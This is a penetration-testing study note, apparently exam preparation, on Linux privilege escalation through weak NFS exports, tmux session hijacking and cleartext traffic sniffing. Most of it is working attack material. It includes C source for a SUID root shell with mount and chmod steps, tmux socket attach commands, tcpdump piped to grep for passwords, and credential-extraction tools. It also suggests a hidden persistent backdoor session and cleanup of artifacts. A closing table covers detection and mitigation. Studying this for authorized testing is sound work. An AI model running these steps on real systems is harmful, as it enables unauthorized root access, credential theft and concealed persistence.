# 
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** Standard privilege escalation vectors are exhausted, but edge-case misconfigurations exist (e.g., weak NFS exports, active terminal multiplexers, or cleartext network traffic).
>
> **FLOW:** ENUMERATE (`showmount`, `ps aux`, `tcpdump`) → EXPLOIT (SUID via NFS, `tmux attach`, PCredz) → VERIFY CONTEXT
>
> **PRIMARY CHECKS:** `showmount -e`, `cat /etc/exports`, `tmux -S`, `tcpdump`, `no_root_squash`
>
> **GOAL:** Achieve privilege escalation or credential harvesting through environmental misconfigurations, active privileged sessions, or passive network sniffing.

---

## 🎯 OBJECTIVE

Systematically identify and exploit edge-case privilege escalation vectors. While less common than SUID binaries or kernel exploits, weak NFS configurations (`no_root_squash`), hijackable `tmux`/`screen` sessions, and cleartext network traffic frequently provide the critical foothold or root access needed to complete a penetration test.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Quick miscellaneous enumeration script
echo "[+] NFS exports:"; showmount -e localhost 2>/dev/null
echo "[+] Running tmux/screen:"; ps aux | grep -E "tmux|screen"
echo "[+] Network shares:"; mount | grep -E "nfs|cifs|smb"
echo "[+] Traffic capture test:"; timeout 5 tcpdump -i any -c 5 2>/dev/null && echo "tcpdump possible"
```

## Manual

### NFS Configuration Analysis
```bash
# Check local NFS exports for dangerous options
cat /etc/exports | grep "no_root_squash"

# View current NFS mounts
mount | grep nfs
```

### Tmux/Screen Socket Discovery
```bash
# Look for tmux sockets (default and custom locations)
ls -la /tmp/tmux-*
find / -name "*tmux*" -type s 2>/dev/null

# Check socket permissions (e.g., srw-rw---- root devs)
# If you are in the 'devs' group, you can attach!
```

> [!CHECK]  
> **Look for:**
> - NFS exports with `no_root_squash` (allows client root to act as server root).
> - `tmux` or `screen` processes running as `root` or another privileged user.
> - Availability of `tcpdump`, `tshark`, or `wireshark` for passive sniffing.

---

# 🧭 02 — DECISION TREE

```text
                     STANDARD PRIVESC EXHAUSTED
                          │
                          ▼
                 Check for Edge-Case Vectors
                    │
        ┌───────────┼───────────┐
        ▼           ▼           ▼
    NFS Exports   Tmux/Screen   Network Traffic
        │           │           │
        ▼           ▼           ▼
  no_root_squash?  Socket readable?  tcpdump available?
        │           │           │
       YES         YES         YES
        │           │           │
        ▼           ▼           ▼
  Compile SUID   tmux -S attach  Capture PCAP / PCredz
  Shell via NFS  → Root Shell    → Extract Cleartext Creds
        │           │           │
        └─────┬─────┴─────┬─────┘
              ▼           ▼
         Verify Root / Credential Access
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Weak NFS Privileges (`no_root_squash`)

> [!WHEN]  
> An NFS share is exported with the `no_root_squash` option, allowing the client's root user to retain root privileges on the server.

### EXPLOIT
```bash
# 1. On ATTACKER machine: Create a malicious SUID binary
cat > shell.c << 'EOF'
#include <stdio.h>
#include <unistd.h>
int main() {
    setuid(0);
    setgid(0);
    system("/bin/bash");
    return 0;
}
EOF

# 2. Compile the binary
gcc shell.c -o root_shell

# 3. Mount the vulnerable NFS share locally (as root on attacker)
sudo mkdir -p /mnt/nfs_share
sudo mount -t nfs 172.16.5.25:/vulnerable_path /mnt/nfs_share

# 4. Copy the binary to the share and set the SUID bit
sudo cp root_shell /mnt/nfs_share/
sudo chmod u+s /mnt/nfs_share/root_shell

# 5. On TARGET machine: Execute the SUID binary
cd /vulnerable_path
./root_shell
# Expected: You are now root on the target system.
```

---

## Attack Vector 2 — Tmux Session Hijacking

> [!WHEN]  
> A privileged user (e.g., `root` or `admin`) has an active `tmux` or `screen` session, and the socket file has weak permissions or shared group access.

### EXPLOIT
```bash
# 1. Identify the tmux socket path and permissions
ls -la /tmp/tmux-*/default
# Example: srw-rw---- 1 root devs 0 Sep 1 06:27 /tmp/tmux-1000/default

# 2. Verify your group membership (e.g., if you are in 'devs')
id

# 3. Attach to the session using the socket path
tmux -S /tmp/tmux-1000/default attach

# Alternative: List sessions first (if permissions allow)
tmux -S /tmp/tmux-1000/default list-sessions
```
*💡 Pro-Tip: If you gain temporary root access, you can create a persistent backdoor session: `tmux -S /tmp/.hidden_backdoor new -s root_shell` and set group permissions for later hijacking.*

---

## Attack Vector 3 — Passive Traffic Capture

> [!WHEN]  
> You have the capability to run packet capture tools (`tcpdump`, `tshark`) and suspect cleartext credentials are traversing the network (e.g., FTP, Telnet, HTTP, or unencrypted database traffic).

### EXPLOIT
```bash
# 1. Real-time cleartext credential hunting
sudo tcpdump -i any -A | grep -iE "pass=|user=|login|auth"

# 2. Capture traffic to a PCAP file for offline analysis
sudo tcpdump -i any -w /tmp/capture.pcap

# 3. Extract credentials using specialized tools
# PCredz (Real-time extraction)
sudo python3 PCredz.py -i eth0

# net-creds (Post-capture analysis)
python3 net-creds.py /tmp/capture.pcap

# Manual string extraction
strings /tmp/capture.pcap | grep -iE "password|username|token"
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify NFS Root Escalation
whoami
# Expected: root

# Verify Tmux Hijack
whoami; id
# Expected: The user who originally created the tmux session (e.g., root)

# Verify Captured Credentials
# Test extracted credentials via SSH, RDP, or web login
```

> [!SUCCESS]  
> You have successfully escalated privileges to root via NFS/Tmux, or harvested valid credentials from network traffic.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Edge-case exploits can leave obvious artifacts. Clean up to maintain operational security.

### Action
```bash
# 1. NFS Cleanup (on target)
rm -f /vulnerable_path/root_shell

# 2. NFS Cleanup (on attacker)
sudo umount /mnt/nfs_share
sudo rm -rf /mnt/nfs_share shell.c root_shell

# 3. Tmux Cleanup
# Detach from the session: Ctrl+B, then D
# (Do not kill the session unless explicitly scoped, as it may disrupt the user)

# 4. Traffic Capture Cleanup
rm -f /tmp/capture.pcap
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
MISCELLANEOUS PRIVESC WORKFLOW
│
├── 1. NFS: showmount -e → mount → compile SUID → chmod u+s → execute
├── 2. Tmux: ps aux | grep tmux → ls -la /tmp/tmux-* → tmux -S <socket> attach
└── 3. Traffic: tcpdump -i any -A | grep -i "pass" → PCredz/net-creds
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command |
|---|---|
| Check NFS Exports | `showmount -e 172.16.5.25` |
| Check NFS Config | `cat /etc/exports \| grep "no_root_squash"` |
| Mount NFS Share | `sudo mount -t nfs 172.16.5.25:/path /mnt` |
| Compile SUID Shell | `gcc shell.c -o shell && chmod u+s shell` |
| Find Tmux Sockets | `find / -name "*tmux*" -type s 2>/dev/null` |
| Hijack Tmux Session | `tmux -S /path/to/socket attach` |
| Real-time Sniffing | `sudo tcpdump -i any -A \| grep -iE "pass\|user\|login"` |
| Capture PCAP | `sudo tcpdump -i any -w capture.pcap` |
| Extract from PCAP | `python3 net-creds.py capture.pcap` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| NFS `no_root_squash` | Unexpected root-owned file creation on NFS shares | Use `root_squash` (default) in `/etc/exports`; restrict NFS exports to specific IPs. |
| Tmux Hijacking | Unusual process tree showing multiple users attached to one tmux socket | Restrict socket permissions (`chmod 700`); avoid running multiplexers as root unless necessary. |
| Traffic Capture | Execution of `tcpdump`, `tshark`, or `PCredz` by non-root users | Restrict `CAP_NET_RAW` capability; monitor for promiscuous mode activation on interfaces. |
| Cleartext Protocols | IDS/IPS alerts on FTP, Telnet, or HTTP POST requests | Enforce encryption (SFTP, SSH, HTTPS); disable legacy cleartext services. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The "boring" misconfigurations are often the most reliable.** When kernel exploits fail and SUID binaries are patched, edge-case vectors like `no_root_squash` NFS exports or a forgotten root `tmux` session become the golden ticket. Always check `showmount -e` and `ps aux | grep tmux` during your initial enumeration. If you have packet capture capabilities, a few minutes of `tcpdump` can yield cleartext credentials that bypass the need for exploitation entirely.

> [!TLDR]  
> **1. Check NFS (`showmount`) → 2. Check Tmux (`ps aux`) → 3. Check Network (`tcpdump`) → 4. Exploit Misconfiguration → 5. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

